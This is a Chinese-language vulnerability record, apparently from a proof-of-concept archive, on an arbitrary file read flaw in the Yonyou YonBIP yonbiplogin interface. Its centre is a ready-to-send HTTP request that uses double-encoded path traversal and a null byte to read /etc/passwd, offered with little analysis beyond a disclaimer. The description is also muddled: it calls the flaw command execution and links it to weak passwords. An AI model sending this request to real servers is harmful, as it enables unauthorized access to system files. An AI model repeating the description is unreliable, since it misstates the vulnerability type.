---
title: 用友Yonbip yonbiplogin接口存在任意文件读取漏洞
cve: ''
severity: 高危
type: 任意文件读取
vendor: 用友
product: 用友YonBIP
published: '2024-11-11'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8440.html
biupoc_url: https://poc.biu.life/ti/hKEIKsWq7ER3ZCK6YddXJZSeisS22fF67qUXp3pTNQzSPtyBQPIceBrKARWzFWAP8j4jDkAwTRBIoozeyiBEMg5WCfNgh7dOhQVTqHwlnZtwA7u9
references:
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BYonBIP%E9%AB%98%E7%BA%A7%E7%89%88yonbiplogin%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/IDHALASHAO/article/details/143888750
- https://cn-sec.com/archives/3394914.html
- https://ddpoc.com/DVB-2024-8440.html
---

# 用友Yonbip yonbiplogin接口存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hKEIKsWq7ER3ZCK6YddXJZSeisS22fF67qUXp3pTNQzSPtyBQPIceBrKARWzFWAP8j4jDkAwTRBIoozeyiBEMg5WCfNgh7dOhQVTqHwlnZtwA7u9) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件读取
- **影响产品**：用友YonBIP
- **收录日期**：2024-11-11
- **PoC 状态**：Public

## 描述

用友Yonbipyonbiplogin接口存在任意文件读取漏洞为Web站点的网络安全漏洞,它允许攻击者在受影响的系统上执行恶意命令。这种漏洞常见于未采取强密码策略的系统，容易导致数据泄露、账户被盗等安全问题，建议立即修复，下载升级官方最新补丁包对接口鉴权等。

## PoC

```http
GET /iuap-apcom-workbench/ucf-wh/yonbiplogin/..%252F..%252F..%252F..%252F..%252F..%252F..%252F..%252F..%252F..%252Fetc%252Fpasswd%2500.jpg.js HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/101.0.4951.54 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Connection: close
```

独立文件：[`pocs/2024/2024_用友yonbip-yonbiplogin接口存在任意文件读取漏洞.http`](../../pocs/2024/2024_用友yonbip-yonbiplogin接口存在任意文件读取漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8440.html
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BYonBIP%E9%AB%98%E7%BA%A7%E7%89%88yonbiplogin%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/IDHALASHAO/article/details/143888750
- https://cn-sec.com/archives/3394914.html
- https://ddpoc.com/DVB-2024-8440.html
